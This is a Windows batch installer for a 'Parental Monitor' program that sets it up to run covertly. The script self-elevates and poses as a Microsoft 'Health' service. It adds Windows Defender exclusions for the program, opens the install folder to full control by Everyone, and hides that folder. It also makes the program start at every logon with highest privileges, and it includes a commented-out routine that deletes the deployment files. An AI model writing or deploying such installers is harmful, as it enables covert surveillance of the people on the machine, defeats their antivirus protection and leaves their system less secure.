@echo off
:: ============================================================
::  Parental Monitor - Silent Installer (Robust)
::  Fixes Permission Denied & Dual Start issues
:: ============================================================

:: Check if admin
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

:: === ELEVATED & HIDDEN ===
cd /d "%~dp0"

set "D=C:\ProgramData\Microsoft\Health"
set "T=MicrosoftHealthService"
set "S=%~dp0"

:: 1. Stop old instance
taskkill /f /im monitor.exe >nul 2>&1
schtasks /delete /tn "%T%" /f >nul 2>&1
reg delete "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "%T%" /f >nul 2>&1

:: 2. Create directory
if not exist "%D%" mkdir "%D%" >nul 2>&1
if not exist "%D%\logs" mkdir "%D%\logs" >nul 2>&1

:: 3. Add Defender exclusion
powershell -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath '%D%'; Add-MpPreference -ExclusionProcess 'monitor.exe'" >nul 2>&1

:: 4. Copy files
copy /y "%S%monitor.exe" "%D%\monitor.exe" >nul 2>&1
copy /y "%S%config.json" "%D%\config.json" >nul 2>&1

:: 5. FIX PERMISSIONS: Grant Everyone Full Control (Solves Errno 13)
icacls "%D%" /grant Everyone:(OI)(CI)F /T /Q >nul 2>&1

:: 6. Hide directory
attrib +h +s "%D%" >nul 2>&1

:: 7. Auto-start: Scheduled Task ONLY (No Registry)
::    Runs with HIGHEST privileges at logon
schtasks /create /tn "%T%" /tr "\"%D%\monitor.exe\"" /sc onlogon /rl highest /f >nul 2>&1

:: 8. Start monitor now
start "" "%D%\monitor.exe"

:: 9. Self-delete deployment files (DISABLED by request)
:: set "C=%temp%\~c.bat"
:: > "%C%" echo @echo off
:: >> "%C%" echo ping -n 4 127.0.0.1 ^>nul
:: >> "%C%" echo del /f /q "%S%monitor.exe" ^>nul 2^>^&1
:: >> "%C%" echo del /f /q "%S%config.json" ^>nul 2^>^&1
:: >> "%C%" echo del /f /q "%S%install.bat" ^>nul 2^>^&1
:: >> "%C%" echo rmdir "%S%" ^>nul 2^>^&1
:: >> "%C%" echo del /f /q "%C%"
:: start /b "" cmd /c "%C%"
